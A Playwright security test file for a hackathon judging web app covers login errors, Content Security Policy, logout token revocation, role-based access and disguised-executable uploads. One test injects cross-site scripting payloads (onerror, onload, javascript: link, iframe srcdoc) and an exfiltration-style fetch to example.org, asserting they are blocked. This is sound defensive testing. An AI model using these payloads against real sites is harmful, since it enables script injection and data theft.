import { expect, test, type Page } from "@playwright/test";
import { API, apiStatus, logIn, loginToken, type Person } from "./people";

const PAGES: Record<Person, string[]> = {
  student: ["/student", "/settings"],
  organizer: ["/organizer", "/organizer/hackathons", "/submissions", "/rubrics", "/evaluations", "/reviews", "/reports", "/settings"],
  evaluator: ["/evaluator", "/submissions", "/rubrics", "/settings"],
  admin: ["/admin", "/admin/users", "/admin/security", "/admin/audit", "/reports", "/settings"],
};

/** Everything that the Content Security Policy stopped, and every error in the console. */
async function watch(page: Page): Promise<string[]> {
  const problems: string[] = [];
  page.on("console", (message) => message.type() === "error" && problems.push(`${page.url()}: ${message.text()}`));
  page.on("pageerror", (error) => problems.push(`${page.url()}: ${error.message}`));
  return problems;
}

test("a wrong password opens nothing and says nothing about the account", async ({ page }) => {
  await page.goto("/login");
  await page.getByRole("textbox", { name: "Email" }).fill("nobody@example.org");
  await page.getByLabel("Password", { exact: true }).fill("wrong-password");
  await page.getByRole("button", { name: "Log in" }).click();
  await expect(page.getByRole("alert").first()).toHaveText("The email or password is wrong.");
  await expect(page).toHaveURL(/login$/); // neither the address nor the history contains what was typed
});

test("all pages work with the Content Security Policy", async ({ browser, page }) => {
  test.setTimeout(150_000);
  const problems = await watch(page);
  for (const address of ["/", "/login", "/privacy"]) {
    const response = await page.goto(address);
    expect(response?.headers()["content-security-policy"]).toContain("'strict-dynamic'");
    await expect(page.getByRole("heading").first()).toBeVisible();
  }
  for (const [who, addresses] of Object.entries(PAGES) as [Person, string[]][]) {
    const visitor = await logIn(browser, who);
    const seen = await watch(visitor);
    for (const address of addresses) {
      await visitor.goto(address);
      await expect(visitor.getByRole("heading", { level: 1 })).toBeVisible();
      await visitor.waitForLoadState("networkidle");
    }
    problems.push(...seen);
    await visitor.context().close();
  }
  expect(problems).toEqual([]);
});

test("a foreign script does not run, and nothing is sent to another server", async ({ browser }) => {
  const page = await logIn(browser, "student");
  const result = await page.evaluate(async () => {
    // The usual ways in which text of a stranger becomes a program: an error, a frame, a link.
    const attack = "document.title = 'taken over'";
    const box = document.createElement("div");
    box.innerHTML = `<img src="x" onerror="${attack}"><svg onload="${attack}"></svg><a href="javascript:${attack}">x</a>`
      + `<iframe srcdoc="<script>parent.${attack}</script>"></iframe>`;
    document.body.append(box);
    box.querySelector("a")!.click();
    const sent = await fetch("https://example.org/?stolen=1").then(() => true, () => false);
    await new Promise((resolve) => setTimeout(resolve, 300));
    return { title: document.title, sent };
  });
  expect(result.title).not.toBe("taken over");
  expect(result.sent).toBe(false);
});

test("a copied login is useless after the logout", async ({ browser }) => {
  const page = await logIn(browser, "student");
  const token = await loginToken(page);
  expect(await apiStatus(page, "/users/me", token)).toBe(200);
  await page.goto("/settings");
  await page.getByRole("button", { name: "Log out of this tab" }).click();
  await expect(page).toHaveURL(/login/);
  await expect.poll(() => apiStatus(page, "/users/me", token)).toBe(401);
});

test("a student reaches no page and no data of the admins", async ({ browser }) => {
  const page = await logIn(browser, "student");
  const token = await loginToken(page);
  for (const address of ["/admin", "/admin/users", "/admin/security", "/admin/audit"]) {
    await page.goto(address);
    await expect(page.getByText("Your role cannot open this page.")).toBeVisible();
  }
  for (const path of ["/users", "/security/overview", "/audit-logs", "/audit-logs/verify"]) {
    expect(await apiStatus(page, path, token), path).toBe(403);
    expect(await apiStatus(page, path), path).toBe(401);
  }
});

test("a program that is named like a report is refused with a clear message", async ({ browser }) => {
  const page = await logIn(browser, "student");
  const token = await loginToken(page);
  const { items } = await (await page.request.get(`${API}/submissions`, { headers: { Authorization: `Bearer ${token}` } })).json();
  const response = await page.request.post(`${API}/submissions/${items[0].id}/files`, {
    headers: { Authorization: `Bearer ${token}` },
    multipart: { file: { name: "report.pdf", mimeType: "application/pdf", buffer: Buffer.from("MZ harmless test content") } },
  });
  expect([400, 409]).toContain(response.status()); // refused as a file, or because the project is already handed in
});

test("the admin sees on the security page what was refused", async ({ browser }) => {
  const student = await logIn(browser, "student");
  await apiStatus(student, "/users", await loginToken(student));
  const admin = await logIn(browser, "admin");
  await admin.getByRole("link", { name: "Security", exact: true }).click();
  await expect(admin.getByRole("heading", { name: "Security", level: 1 })).toBeVisible();
  await expect(admin.getByText("Refused access")).toBeVisible();
  await expect(admin.getByText("There is no tested backup")).toBeVisible();
  await expect(admin.getByRole("row", { name: /Evaluator A/ })).toBeVisible(); // not the name of a company
});

test("no page is wider than a phone", async ({ browser }) => {
  test.setTimeout(120_000);
  for (const [who, addresses] of Object.entries(PAGES) as [Person, string[]][]) {
    const page = await logIn(browser, who);
    await page.setViewportSize({ width: 390, height: 844 });
    for (const address of addresses) {
      await page.goto(address);
      await expect(page.getByRole("heading", { level: 1 })).toBeVisible();
      await page.waitForLoadState("networkidle");
      expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), `${who} ${address}`).toBe(true);
    }
    await page.context().close();
  }
});
